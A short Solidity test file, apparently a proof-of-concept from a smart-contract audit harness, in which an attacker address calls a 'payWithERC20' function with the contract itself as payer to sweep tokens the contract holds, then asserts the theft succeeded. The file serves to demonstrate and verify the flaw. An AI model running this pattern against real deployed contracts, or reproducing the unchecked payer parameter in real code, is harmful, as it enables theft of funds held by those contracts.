// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_406_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 amount = 100e18;
        // Contract holds tokens (e.g. direct transfer / accidental send)
        mockToken.mint(address(blueprint), amount);

        address attacker = address(0xBAD);
        _victim(address(blueprint));
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker tries to sweep contract-held tokens: contract is both spender and from
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, address(blueprint), attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertGt(afterBal - beforeBal, 0, "no theft of contract-held tokens");
    }
}
